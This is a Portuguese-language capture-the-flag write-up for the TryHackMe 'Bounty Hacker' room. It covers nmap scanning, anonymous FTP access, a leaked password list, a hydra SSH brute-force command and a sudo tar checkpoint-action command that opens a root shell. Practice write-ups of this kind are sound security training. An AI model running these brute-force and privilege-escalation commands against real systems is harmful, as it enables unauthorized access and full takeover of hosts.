# Bounty Hacker — TryHackMe

- **Plataforma:** TryHackMe
- **Link:** https://tryhackme.com/r/room/cowboyhacker
- **Objetivo:** Obter acesso inicial, escalar privilégios e capturar as flags.
- **Data estimada:** Abril/2024

---

## 1. Reconhecimento e Varredura

Comecei executando o `nmap` para identificar as portas abertas:

```text
21/tcp  FTP
22/tcp  SSH
80/tcp  HTTP
```

## 2. Enumeração

Na porta `80`, encontrei uma pequena história que citava alguns nomes possíveis para utilizar como usuários no SSH:

```text
Ed
Spike
Jet
Faye
Ein
```

Rodei o `dirsearch`, mas não encontrei nenhum diretório relevante.

Parti então para o serviço FTP (porta `21`) e testei o login anônimo:

```text
ftp <IP_DA_MAQUINA>
Connected to 10.10.63.34.
220 (vsFTPd 3.0.3)
Name (10.10.63.34:root): anonymous
```

Com o acesso anônimo permitido, encontrei dois arquivos: `locks.txt` e `task.txt`.

O arquivo `locks.txt` continha uma lista de possíveis senhas:

```text
rEddrAGON
ReDdr4g0nSynd!cat3
Dr@gOn$yn9icat3
R3DDr46ONSYndIC@Te
ReddRA60N
R3dDrag0nSynd1c4te
dRa6oN5YNDiCATE
ReDDR4g0n5ynDIc4te
R3Dr4gOn2044
RedDr4gonSynd1cat3
R3dDRaG0Nsynd1c@T3
Synd1c4teDr@g0n
reddRAg0N
REddRaG0N5yNdIc47e
Dra6oN$yndIC@t3
4L1mi6H71StHeB357
rEDdragOn$ynd1c473
DrAgoN5ynD1cATE
ReDdrag0n$ynd1cate
Dr@gOn$yND1C4Te
RedDr@gonSyn9ic47e
REd$yNdIc47e
dr@goN5YNd1c@73
rEDdrAGOnSyNDiCat3
r3ddr@g0N
ReDSynd1ca7e
```

Já o arquivo `task.txt` continha uma lista de tarefas assinada por `lin`:

```text
1.) Protect Vicious.
2.) Plan for Red Eye pickup on the moon.

-lin
```

## 3. Acesso Inicial (Força Bruta no SSH)

Com a lista de usuários (incluindo `lin`) e a lista de senhas (`locks.txt`), executei o `hydra` contra o serviço SSH:

```bash
hydra -L usuarios.txt -P locks.txt ssh://<IP_DA_MAQUINA>
```

O `hydra` encontrou as credenciais válidas:

- **Usuário:** `lin`
- **Senha:** `RedDr4gonSynd1cat3`

Acessando via SSH com essas credenciais, capturei a primeira flag:

- **Flag de usuário:** `<FLAG_REDACTED>`

## 4. Escalação de Privilégios

Verifiquei os comandos que o usuário `lin` podia executar com `sudo`:

```bash
sudo -l
```

Saída:

```text
User lin may run the following commands on bountyhacker:
    (root) /bin/tar
```

Consultando o [GTFOBins](https://gtfobins.github.io/), encontrei o *bypass* para o binário `tar`:

```bash
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

Esse comando define um *checkpoint* durante a compactação de `/dev/null` e, ao atingi-lo, executa `/bin/sh` com privilégios de `root`.

Com acesso `root`, capturei a flag final:

- **Flag de root:** `<FLAG_REDACTED>`
